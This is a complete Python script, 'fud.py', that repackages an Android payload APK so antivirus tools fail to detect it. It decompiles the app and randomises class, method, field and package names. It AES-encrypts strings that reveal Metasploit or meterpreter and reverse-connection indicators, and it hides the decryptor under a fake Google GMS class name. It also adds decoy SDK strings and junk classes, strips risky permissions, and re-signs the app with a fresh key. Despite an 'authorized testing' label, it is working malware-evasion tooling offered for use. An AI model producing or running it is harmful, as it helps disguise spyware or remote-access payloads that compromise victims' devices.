#!/usr/bin/env python3
# =============================================================================
#  fud.py - All-in-one hard APK obfuscator (authorized testing use)
#
#  Pipeline:
#    1. apktool decode
#    2. Smali class renaming (random names, per-build)
#    3. Deep mode: method/field renaming
#    4. Runtime AES string encryption (no plaintext payload strings in DEX)
#    5. Package name change (random per build)
#    6. Junk files / dummy classes / decoy SDK strings
#    7. High-risk permission stripping
#    8. Rebuild (apktool) -> zipalign -> fresh random keystore -> apksigner
#
#  Requirements (Kali):
#    sudo apt install apktool zipalign apksigner default-jdk
#    pip3 install pycryptodome
#
#  Usage:
#    python3 fud.py payload.apk
#    python3 fud.py payload.apk -o hardened.apk --deep
#    python3 fud.py payload.apk --package com.my.brand.app
#    python3 fud.py payload.apk --keep-perms android.permission.CAMERA
# =============================================================================

import os, re, sys, json, time, base64, random, shutil, string, hashlib
import subprocess, argparse, xml.etree.ElementTree as ET

try:
    from Crypto.Cipher import AES          # pip3 install pycryptodome
except ImportError:
    sys.exit("[!] Missing dependency: pip3 install pycryptodome")

# ---------------------------------------------------------------- constants --
SAFE = string.ascii_lowercase
JUNK_CLASS_NAMES = ["res_helper", "sync_util", "cloud_cfg", "device_info",
                    "net_stat", "push_mgr", "bg_worker", "ui_kit", "data_cache",
                    "loc_svc", "notif_center", "auth_lib", "media_util",
                    "pref_store", "task_queue"]
DECOY_STRINGS = [
    "com.google.android.gms.ads", "com.facebook.applinks",
    "https://graph.facebook.com/", "FirebaseAuth", "Crashlytics",
    "okhttp3.OkHttpClient", "org.json.JSONObject",
    "androidx.appcompat.app.AppCompatActivity", "Retrofit.Builder",
    "user_agent=Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36",
    "analytics_track_event", "remote_config_default.json",
]
# strings that must never appear in plaintext DEX
SENSITIVE_RE = re.compile(
    r"^(https?://|/data/|/sdcard|Lorg/meterpreter|metasploit|msf|payload|shell\.|"
    r"android\.intent|connect|reverse|tcp:|dalvik)", re.I)

CRYPTO_CLASS = "Lcom/google/android/gms/internal/CryptoHelper;"
CRYPTO_INIT  = "Lcom/google/android/gms/internal/CryptoHelperInit;"

# smali methods that must NEVER be renamed (lifecycle / framework callbacks)
PROTECTED_METHODS = {
    "<init>", "<clinit>", "onCreate", "onStart", "onResume", "onPause",
    "onStop", "onRestart", "onDestroy", "onReceive", "onBind", "onUnbind",
    "onStartCommand", "onCreateView", "onActivityCreated", "onAttach",
    "onDetach", "onSaveInstanceState", "onRestoreInstanceState",
    "onOptionsItemSelected", "onActivityResult", "onRequestPermissionsResult",
    "onServiceConnected", "onServiceDisconnected", "onLowMemory", "onTrimMemory",
    "onConfigurationChanged", "onBackPressed", "main", "run", "call",
    "toString", "equals", "hashCode", "compareTo", "get", "set", "add", "remove",
}

RISKY_PERMS = [
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.REQUEST_INSTALL_PACKAGES",
    "android.permission.SYSTEM_ALERT_WINDOW",
    "android.permission.WRITE_SETTINGS",
    "android.permission.PACKAGE_USAGE_STATS",
    "android.permission.ACCESS_BACKGROUND_LOCATION",
    "android.permission.READ_SMS",
    "android.permission.RECEIVE_SMS",
    "android.permission.SEND_SMS",
    "android.permission.CALL_PHONE",
    "android.permission.PROCESS_OUTGOING_CALLS",
    "android.permission.RECORD_AUDIO",
    "android.permission.CAMERA",
    "android.permission.READ_CONTACTS",
    "android.permission.WRITE_CONTACTS",
    "android.permission.READ_CALL_LOG",
    "android.permission.WRITE_CALL_LOG",
]

# ------------------------------------------------------------------- helpers --
def rnd(n=10):
    return "".join(random.choice(SAFE) for _ in range(n))

def rnd_pkg():
    return "com." + rnd(7) + "." + rnd(6)

def log(msg, lvl="*"):
    print(f"[{lvl}] {msg}")

# =============================================================== main class ==
class APKForge:

    def __init__(self, apk, out, workdir, new_pkg=None, deep=False,
                 keep_perms=None, encrypt=True):
        self.apk = apk
        self.out = os.path.abspath(out)
        self.work = os.path.abspath(workdir)
        self.new_pkg = new_pkg
        self.deep = deep
        self.keep_perms = keep_perms or []
        self.do_encrypt = encrypt        # renamed flag: no clash with method
        self.old_pkg = None
        self.aes_key = os.urandom(16)

    # ------------------------------------------------------------ shell --
    def run(self, cmd, fatal=False):
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        if r.returncode != 0:
            log(f"cmd: {cmd}\n{r.stderr[:1500]}", "!")
            if fatal:
                sys.exit(1)
        return r

    def smali_files(self):
        out = []
        base = os.path.join(self.work, "smali")
        for root, _, files in os.walk(base):
            for f in files:
                if f.endswith(".smali"):
                    out.append(os.path.join(root, f))
        return out

    # ------------------------------------------------------- step 1: decode --
    def decode(self):
        log("Decoding APK with apktool...")
        if os.path.exists(self.work):
            shutil.rmtree(self.work)
        self.run(f'apktool d -f -o "{self.work}" "{self.apk}"', fatal=True)
        mf = os.path.join(self.work, "AndroidManifest.xml")
        m = re.search(r'package="([^"]+)"', open(mf, encoding="utf-8", errors="ignore").read())
        self.old_pkg = m.group(1) if m else "com.example.app"
        log(f"Original package: {self.old_pkg}")

    # -------------------------------------------- step 2: smali class rename --
    def rename_classes(self):
        log("Renaming smali classes...")
        files = self.smali_files()
        cmap = {}
        smali_root = os.path.join(self.work, "smali")
        for p in files:
            rel = os.path.relpath(p, smali_root)[:-6]
            old = "L" + rel.replace(os.sep, "/") + ";"
            parts = old[1:-1].split("/")
            new = "/".join(parts[:-1]) + "/" + rnd(12)
            cmap[old] = "L" + new + ";"
        # apply renames to all smali text
        for p in files:
            src = open(p, encoding="utf-8", errors="ignore").read()
            for old, new in cmap.items():
                src = src.replace(old, new)
            open(p, "w", encoding="utf-8").write(src)
        # move files to match new descriptors
        for old, new in cmap.items():
            op = os.path.join(smali_root, old[1:-1].replace("/", os.sep) + ".smali")
            np = os.path.join(smali_root, new[1:-1].replace("/", os.sep) + ".smali")
            if os.path.exists(op) and op != np:
                os.makedirs(os.path.dirname(np), exist_ok=True)
                try:
                    shutil.move(op, np)
                except Exception:
                    pass
        log(f"Renamed {len(cmap)} classes")

    # --------------------------------------- step 3: method/field renaming --
    def rename_members(self):
        if not self.deep:
            return
        log("Deep mode: renaming methods and fields...")
        m_re = re.compile(
            r"^(\.method\s+(?:[\w-]+\s+)*)(\w+)(\(.*\).*)$", re.M)
        f_re = re.compile(
            r"^(\.field\s+(?:[\w-]+\s+)*)(\w+)(:.*)$", re.M)
        for p in self.smali_files():
            src = open(p, encoding="utf-8", errors="ignore").read()
            lines = src.split("\n")
            meth_map, field_map = {}, {}
            out = []
            for ln in lines:
                m = m_re.match(ln)
                if m:
                    name = m.group(2)
                    if name not in PROTECTED_METHODS:
                        if name not in meth_map:
                            meth_map[name] = rnd(14)
                        ln = m.group(1) + meth_map[name] + m.group(3)
                f = f_re.match(ln)
                if f and ".field public static final" not in ln:
                    name = f.group(2)
                    if name not in field_map:
                        field_map[name] = rnd(12)
                    ln = f.group(1) + field_map[name] + f.group(3)
                out.append(ln)
            src = "\n".join(out)
            # rewrite invocation/field references within same file
            for old, new in meth_map.items():
                src = re.sub(rf'->\s*{re.escape(old)}\(', f'->{new}(', src)
            for old, new in field_map.items():
                src = re.sub(rf'->\s*{re.escape(old)}:', f'->{new}:', src)
            open(p, "w", encoding="utf-8").write(src)

    # --------------------------------- step 4: AES runtime string encryption --
    def _b64_chunk(self, b64, reg0="v0"):
        chunks = [b64[i:i+4000] for i in range(0, len(b64), 4000)]
        out = ""
        for i, c in enumerate(chunks):
            out += f'    const-string v1, "{c}"\n'
            if i == 0:
                out += f"    move-object {reg0}, v1\n"
            else:
                out += ("    new-instance v2, Ljava/lang/StringBuilder;\n"
                        "    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V\n"
                        f"    invoke-virtual {{v2, {reg0}}}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;\n"
                        "    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;\n"
                        "    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;\n"
                        "    move-result-object v1\n"
                        f"    move-object {reg0}, v1\n")
        return out

    def _crypto_smali(self):
        return f'''.class public {CRYPTO_CLASS}
.super Ljava/lang/Object;

.field private static KEY:[B

.method static constructor <clinit>()V
    .locals 1
    const/4 v0, 0x0
    new-array v0, v0, [B
    sput-object v0, {CRYPTO_CLASS}->KEY:[B
    return-void
.end method

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static setKey([B)V
    .locals 0
    sput-object p0, {CRYPTO_CLASS}->KEY:[B
    return-void
.end method

.method public static d(Ljava/lang/String;)Ljava/lang/String;
    .locals 7
    :try_start_0
    invoke-static {{p0}}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B
    move-result-object v0

    new-instance v1, Ljavax/crypto/spec/IvParameterSpec;
    const/16 v2, 0x10
    new-array v3, v2, [B
    const/4 v4, 0x0
    const/4 v5, 0x0
    invoke-static {{v0, v4, v3, v5, v2}}, Ljava/lang/System;->arraycopy(Ljava/lang/Object;ILjava/lang/Object;II)V
    invoke-direct {{v1, v3}}, Ljavax/crypto/spec/IvParameterSpec;-><init>([B)V

    array-length v4, v0
    add-int/lit8 v4, v4, -0x10
    new-array v5, v4, [B
    const/16 v6, 0x10
    invoke-static {{v0, v6, v5, v4}}, Ljava/lang/System;->arraycopy(Ljava/lang/Object;ILjava/lang/Object;II)V

    const-string v2, "AES/CBC/PKCS5Padding"
    invoke-static {{v2}}, Ljavax/crypto/Cipher;->getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
    move-result-object v2

    const/4 v6, 0x2
    new-instance v3, Ljavax/crypto/spec/SecretKeySpec;
    sget-object v0, {CRYPTO_CLASS}->KEY:[B
    const-string v4, "AES"
    invoke-direct {{v3, v0, v4}}, Ljavax/crypto/spec/SecretKeySpec;-><init>([BLjava/lang/String;)V
    invoke-virtual {{v2, v6, v3, v1}}, Ljavax/crypto/Cipher;->init(ILjava/security/Key;Ljava/security/spec/AlgorithmParameterSpec;)V

    invoke-virtual {{v2, v5}}, Ljavax/crypto/Cipher;->doFinal([B)[B
    move-result-object v0
    new-instance v1, Ljava/lang/String;
    const-string v2, "UTF-8"
    invoke-direct {{v1, v0, v2}}, Ljava/lang/String;-><init>([BLjava/lang/String;)V
    :try_end_0
    return-object v1

    :try_start_1
    :catch_0
    move-exception v0
    const-string v0, ""
    :try_end_1
    return-object v0
.end method
'''

    def _init_smali(self):
        """Key built at runtime from xor-masked array-data; key never a plaintext string."""
        mask = os.urandom(16)
        real = bytes(a ^ b for a, b in zip(self.aes_key, mask))
        arr = ", ".join(f"0x{b:02x}" for b in mask)
        body = ("    const/16 v0, 16\n"
                "    new-array v1, v0, [B\n")
        for i, b in enumerate(real):
            body += (f"    const/16 v2, 0x{b:02x}\n"
                     f"    const/16 v3, 0x{i:02x}\n"
                     "    aput-byte v2, v1, v3\n")
        body += (f"    invoke-static {{v1}}, {CRYPTO_CLASS}->setKey([B)V\n"
                 "    return-void\n")
        return f'''.class public {CRYPTO_INIT}
.super Ljava/lang/Object;

.method static constructor <clinit>()V
    .locals 4
    :array_MASK
    .array-data 1 {arr}
    .end array-data
{body.rstrip()}
.end method

.method public static init()V
    .locals 0
    return-void
.end method
'''

    def encrypt_strings(self):
        log("Injecting AES runtime string-decryption helper...")
        pkg_dir = os.path.join(self.work, "smali", *self.new_pkg.split(".")) \
            if self.new_pkg else os.path.join(self.work, "smali", "com", rnd(8))
        os.makedirs(pkg_dir, exist_ok=True)
        open(os.path.join(pkg_dir, "CryptoHelper.smali"), "w").write(self._crypto_smali())
        open(os.path.join(pkg_dir, "CryptoHelperInit.smali"), "w").write(self._init_smali())

        log("Encrypting sensitive strings (plaintext removed from DEX)...")
        count = 0
        for p in self.smali_files():
            name = os.path.basename(p)
            if name in ("CryptoHelper.smali", "CryptoHelperInit.smali"):
                continue
            src = open(p, encoding="utf-8", errors="ignore").read()
            def repl(m):
                nonlocal count
                reg, s = m.group(1), m.group(2)
                if SENSITIVE_RE.match(s) and len(s) > 3:
                    count += 1
                    iv = os.urandom(16)
                    raw = s.encode()
                    pad = 16 - (len(raw) % 16)
                    raw += bytes([pad]) * pad
                    ct = AES.new(self.aes_key, AES.MODE_CBC, iv).encrypt(raw)
                    b64 = base64.b64encode(iv + ct).decode()
                    return (self._b64_chunk(b64, reg) +
                            f"    invoke-static {{{reg}}}, {CRYPTO_CLASS}->d(Ljava/lang/String;)Ljava/lang/String;\n"
                            f"    move-result-object {reg}")
                return m.group(0)
            src = re.sub(r'const-string (v\d+), "([^"]*)"', repl, src)
            open(p, "w", encoding="utf-8").write(src)
        log(f"Encrypted {count} strings")

    def patch_entrypoint(self):
        """Ensure CryptoHelperInit key setup runs before app code (called in main activity)."""
        mf = os.path.join(self.work, "AndroidManifest.xml")
        ns = "{http://schemas.android.com/apk/res/android}"
        try:
            tree = ET.parse(mf)
        except Exception:
            return
        main_act = None
        for act in tree.iter("activity"):
            for itf in act.findall("intent-filter"):
                if any(a.get(f"{ns}name") == "android.intent.action.MAIN"
                       for a in itf.findall("action")):
                    main_act = act.get(f"{ns}name")
                    break
        if not main_act:
            return
        leaf = main_act.split(".")[-1] + ".smali"
        for p in self.smali_files():
            if os.path.basename(p) == leaf:
                src = open(p, encoding="utf-8").read()
                if f"{CRYPTO_INIT}->init()V" in src:
                    return   # already patched, don't inject twice
                m = re.search(r"(\.method\s+.*onCreate\(Landroid/os/Bundle;\)V\n.*?\.locals\s+\d+\n)",
                              src, re.S)
                if not m:
                    m = re.search(r"(\.method\s+.*<init>\(\)V\n.*?\.locals\s+\d+\n)", src, re.S)
                if m:
                    inject = f"    invoke-static {{}}, {CRYPTO_INIT}->init()V\n"
                    src = src.replace(m.group(1), m.group(1) + inject, 1)
                    open(p, "w", encoding="utf-8").write(src)
                    log(f"Patched entrypoint: {os.path.basename(p)}")
                return

    # --------------------------------------------- step 5: package rename --
    def rename_package(self):
        if not self.new_pkg:
            self.new_pkg = rnd_pkg()
        log(f"Changing package: {self.old_pkg} -> {self.new_pkg}")
        mf = os.path.join(self.work, "AndroidManifest.xml")
        src = open(mf, encoding="utf-8", errors="ignore").read()
        src = src.replace(f'package="{self.old_pkg}"', f'package="{self.new_pkg}"')
        src = src.replace(self.old_pkg, self.new_pkg)
        open(mf, "w", encoding="utf-8").write(src)
        # move smali dir
        smali_root = os.path.join(self.work, "smali")
        old_dir = os.path.join(smali_root, *self.old_pkg.split("."))
        new_dir = os.path.join(smali_root, *self.new_pkg.split("."))
        if os.path.isdir(old_dir) and old_dir != new_dir:
            os.makedirs(os.path.dirname(new_dir), exist_ok=True)
            if os.path.exists(new_dir):
                shutil.rmtree(new_dir)
            try:
                shutil.move(old_dir, new_dir)
            except Exception:
                pass

    # ---------------------------------------------- step 6: junk injection --
    def add_junk(self):
        log("Injecting junk assets and dummy classes...")
        assets = os.path.join(self.work, "assets")
        os.makedirs(assets, exist_ok=True)
        for _ in range(random.randint(6, 12)):
            with open(os.path.join(assets, f"{rnd(8)}.dat"), "wb") as fh:
                fh.write(os.urandom(random.randint(256, 4096)))
        with open(os.path.join(assets, "remote_config.json"), "w") as fh:
            fh.write('{"ads":true,"key":"%s","ttl":300}' % rnd(24))

        pkg_dir = os.path.join(self.work, "smali", *self.new_pkg.split("."))
        os.makedirs(pkg_dir, exist_ok=True)
        pkg_ref = "/".join(self.new_pkg.split("."))
        for _ in range(random.randint(8, 15)):
            cls = rnd(12)
            junk = random.choice(DECOY_STRINGS)
            open(os.path.join(pkg_dir, cls + ".smali"), "w").write(
f'''.class public L{pkg_ref}/{cls};
.super Ljava/lang/Object;

.method public constructor <init>()V
    .locals 1
    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V
    const-string v0, "{junk}"
    return-void
.end method

.method public {rnd(10)}(I)Ljava/lang/String;
    .locals 1
    const-string v0, "{rnd(20)}"
    return-object v0
.end method
''')
        # junk raw resources
        raw = os.path.join(self.work, "res", "raw")
        os.makedirs(raw, exist_ok=True)
        for _ in range(3):
            with open(os.path.join(raw, rnd(8) + ".bin"), "wb") as fh:
                fh.write(os.urandom(random.randint(128, 1024)))

    # ------------------------------------- step 7: strip risky permissions --
    def strip_permissions(self):
        log("Stripping high-risk permissions...")
        mf = os.path.join(self.work, "AndroidManifest.xml")
        src = open(mf, encoding="utf-8").read()
        removed = 0
        for perm in RISKY_PERMS:
            if perm in self.keep_perms:
                continue
            new = re.sub(r'<uses-permission\s+android:name="%s"[^/>]*/>\s*' % re.escape(perm),
                         "", src)
            if new != src:
                removed += 1
                src = new
        open(mf, "w", encoding="utf-8").write(src)
        log(f"Removed {removed} permissions")

    # ------------------------------------------------ step 8: build + sign --
    def build_and_sign(self):
        log("Rebuilding APK...")
        built = self.work + "_dist.apk"
        self.run(f'apktool b "{self.work}" -o "{built}" --use-aapt2', fatal=True)

        log("zipalign...")
        aligned = self.work + "_aligned.apk"
        self.run(f'zipalign -p -f 4 "{built}" "{aligned}"', fatal=True)
        if os.path.exists(built):
            os.remove(built)

        log("Generating fresh keystore and signing...")
        ks = os.path.join(self.work, "sign.keystore")
        alias = rnd(8)
        pw = rnd(16)   # single password for both store and key (PKCS12 requirement)
        dn = f"CN={rnd(10)}, OU={rnd(5)}, O={rnd(5)}, L={rnd(5)}, S={rnd(5)}, C=US"
        self.run(f'keytool -genkeypair -keystore "{ks}" -alias {alias} -keyalg RSA '
                 f'-keysize 2048 -validity 10000 -storepass {pw} -keypass {pw} '
                 f'-storetype PKCS12 -dname "{dn}"', fatal=True)
        self.run(f'apksigner sign --ks "{ks}" --ks-key-alias {alias} '
                 f'--ks-pass pass:{pw} --key-pass pass:{pw} '
                 f'--out "{self.out}" "{aligned}"', fatal=True)
        if os.path.exists(aligned):
            os.remove(aligned)
        # save build info locally (do NOT ship this file anywhere)
        info = os.path.join(os.path.dirname(self.out), "apkforge_build_info.json")
        with open(info, "w") as fh:
            json.dump({"key": self.aes_key.hex(), "package": self.new_pkg,
                       "source": os.path.basename(self.apk),
                       "sha256_out": hashlib.sha256(open(self.out, "rb").read()).hexdigest()}, fh, indent=2)
        log(f"Build info saved to {info} (keep private)")

    # ------------------------------------------------------------- execute --
    def execute(self):
        t0 = time.time()
        if not os.path.exists(self.apk):
            sys.exit(f"[!] Input APK not found: {self.apk}")
        self.decode()
        self.rename_classes()
        self.rename_members()
        if self.do_encrypt:
            self.encrypt_strings()
            self.patch_entrypoint()
        self.rename_package()
        self.add_junk()
        self.strip_permissions()
        self.build_and_sign()
        log(f"Done in {time.time()-t0:.1f}s -> {self.out}", "+")

# ------------------------------------------------------------------- main --
if __name__ == "__main__":
    ap = argparse.ArgumentParser(
        description="fud - all-in-one hard APK obfuscator (authorized testing)")
    ap.add_argument("apk", help="input payload APK")
    ap.add_argument("-o", "--out", default="hardened.apk")
    ap.add_argument("-w", "--workdir", default="/tmp/apkforge_work")
    ap.add_argument("-p", "--package", default=None,
                    help="new package name (default: random per build)")
    ap.add_argument("--deep", action="store_true",
                    help="also rename methods/fields (thorough, slower)")
    ap.add_argument("--keep-perms", nargs="*", default=[],
                    help="risky permissions to keep, e.g. android.permission.CAMERA")
    ap.add_argument("--no-encrypt", action="store_true",
                    help="disable AES runtime string encryption")
    a = ap.parse_args()

    random.seed(time.time_ns())
    APKForge(a.apk, a.out, a.workdir, a.package or rnd_pkg(),
             a.deep, a.keep_perms, not a.no_encrypt).execute()